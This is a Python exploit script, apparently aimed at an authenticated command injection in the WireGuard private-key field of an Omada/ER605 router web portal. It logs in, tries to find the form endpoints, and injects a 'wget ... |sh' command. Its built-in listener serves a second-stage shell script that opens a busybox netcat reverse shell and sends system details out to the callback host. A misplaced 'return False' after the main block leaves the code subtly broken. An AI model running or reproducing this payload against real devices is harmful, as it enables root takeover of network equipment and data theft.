#!/usr/bin/env python3
"""05_cve_2025_7850.py — authenticated WireGuard-key command injection driver.

Facts: post-auth Omada portal, WireGuard private-key field, root RCE (CVSS 9.3 AV:A).
Fixed ER605 2.3.1 Build 20251015 Rel.78291. No public PoC: endpoints vary by build.

Usage (lab-confirm the schema first; see --list):
  python3 05_cve_2025_7850.py --base https://192.168.0.1 --user admin --pass admin \
      --callback-ip 10.13.37.20 --listen --apply
  # then open the VPN page and save if --apply misses; payload is printed for paste.

The default payload fetches http://<callback>/p.sh. Listener serves it and logs hits.
Exit codes: 0 request sent, 2 login failed, 3 no candidate accepted (paste manually).
"""
import argparse, http.cookiejar, re, ssl, sys, threading, time, urllib.parse, urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

UA = "Mozilla/5.0 (X11; Linux x86_64) er605-7850/1.0"
LOGIN_PATHS = ["/cgi-bin/luci/", "/"]
PAGES = ["/admin/vpn/wireguard", "/admin/network/wireguard", "/admin/vpn/wireguard/config",
         "/admin/network/wireguard/config"]
SETS = ["/admin/vpn/wireguard/set", "/admin/vpn/wireguard/config/set",
        "/admin/network/wireguard/set", "/admin/network/wireguard/config/set"]
SCRIPT = """#!/bin/sh
(id; uname -a; cat /proc/cmdline) > /tmp/.s 2>/dev/null
(busybox nc {ip} {port} -e /bin/sh &) 2>/dev/null || \
  wget -qO- "http://{ip}:{port}/beacon?uid=$(id -u)" >/dev/null 2>&1
wget -qO- "http://{ip}:{port}/done?data=$(cat /tmp/.s | base64 -w0)" >/dev/null 2>&1
"""


class Listener(BaseHTTPRequestHandler):
    def do_GET(self):
        when = time.strftime("%H:%M:%S")
        print(f"[cb {when}] {self.client_address[0]} GET {self.path}")
        if self.path.startswith("/p.sh"):
            body = SCRIPT.format(ip=ARGS.callback_ip, port=ARGS.listen_port).encode()
            ctype = "text/x-shellscript"
        elif self.path.startswith("/done"):
            body = b"ok"
            ctype = "text/plain"
            q = urllib.parse.urlparse(self.path).query
            b64 = urllib.parse.parse_qs(q).get("data", [""])[0]
            if b64:
                import base64
                print("[cb] --- remote recon ---")
                print(base64.b64decode(b64).decode("utf-8", "replace"))
                print("[cb] --------------------")
        else:
            body = b"?"
            ctype = "text/plain"
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        return


class Session:
    def __init__(self):
        cj = http.cookiejar.CookieJar()
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        self.op = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ctx))
        self.stok = ""
        self.ok = False

    def req(self, path, data=None, timeout=8):
        url = urllib.parse.urljoin(ARGS.base, path)
        body = urllib.parse.urlencode(data).encode() if isinstance(data, dict) else data
        r = urllib.request.Request(url, data=body,
                                   headers={"User-Agent": UA,
                                            "Content-Type": "application/x-www-form-urlencoded"})
        with self.op.open(r, timeout=timeout) as resp:
            return resp.status, resp.geturl(), resp.read(16384)

    def login(self):
        for p in LOGIN_PATHS:
            try:
                st, final, body = self.req(p, {"username": ARGS.user, "password": ARGS.pw})
            except Exception as e:
                print(f"  [{p}] ERR {e}")
                continue
            hay = " ".join([final, body.decode("utf-8", "replace")])
            m = re.search(r"stok[=/]([A-Za-z0-9]+)", hay)
            print(f"  [{p}] {st} stok={'yes' if m else 'no'}")
            if m:
                self.stok, self.ok = m.group(1), True
                return True

    def get(self, path):
        st, final, body = self.req(self.wrap(path))
        return st, body

    def post(self, path, data):
        return self.req(self.wrap(path), data)

    def wrap(self, path):
        if self.stok:
            return f"/cgi-bin/luci/;stok={self.stok}{path}"
        return path


def do_list(s):
    print("[*] candidate VPN pages (200 + 'wireguard'/'privatekey' = likely schema):")
    for p in PAGES:
        try:
            st, body = s.get(p)
        except Exception as e:
            print(f"  {p:<42} ERR {e}")
            continue
        hit = b"wireguard" in body.lower() or b"privatekey" in body.lower()
        print(f"  {p:<42} {st} len={len(body)} schema={'YES' if hit else 'no'}")
        if hit:
            keys = sorted(set(re.findall(rb'name="([^"]+)"', body)))[:25]
            print(f"    fields: {[k.decode('utf-8', 'replace') for k in keys]}")


def do_apply(s, payload):
    forms = [
        {"iface": "wg0", "proto": "wireguard", "privatekey": payload, "port": "51820",
         "address": "10.99.0.2/24", "mtu": "1420", "peer": "", "publickey": "", "endpoint": ""},
        {"name": "wg0", "type": "wireguard", "private_key": payload, "listen_port": "51820",
         "ipaddr": "10.99.0.2/24"},
    ]
    accepted = False
    for path in SETS:
        for i, form in enumerate(forms):
            try:
                st, final, body = s.post(path, form)
            except Exception as e:
                print(f"  [{path} form{i}] ERR {e}")
                continue
            print(f"  [{path} form{i}] {st} body={body[:120]!r}")
            if st < 500:
                accepted = True
    return accepted


def listener():
    srv = ThreadingHTTPServer(("0.0.0.0", ARGS.listen_port), Listener)
    print(f"[*] listener http://0.0.0.0:{ARGS.listen_port}/p.sh")
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def main():
    global ARGS
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--user", required=True)
    ap.add_argument("--pass", dest="pw", required=True)
    ap.add_argument("--callback-ip", required=True)
    ap.add_argument("--listen-port", type=int, default=8000)
    ap.add_argument("--payload", default="")
    ap.add_argument("--list", action="store_true")
    ap.add_argument("--apply", action="store_true")
    ap.add_argument("--listen", action="store_true")
    ARGS = ap.parse_args()
    if not ARGS.payload:
        ARGS.payload = f"KEY;wget -qO- http://{ARGS.callback_ip}:{ARGS.listen_port}/p.sh|sh;"
    print(f"[*] injected key: {ARGS.payload}")
    if ARGS.listen:
        listener()
    s = Session()
    if not s.login():
        print("[-] login failed; verify credentials/portal path")
        sys.exit(2)
    if ARGS.list or ARGS.apply:
        do_list(s)
    if ARGS.apply:
        ok = do_apply(s, ARGS.payload)
        print(f"[*] apply requests sent={'yes' if ok else 'no'}; watch the listener/callback")
        if not ok:
            sys.exit(3)
    if ARGS.listen:
        print("[*] Ctrl-C to stop")
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            pass


if __name__ == "__main__":
    main()

        return False
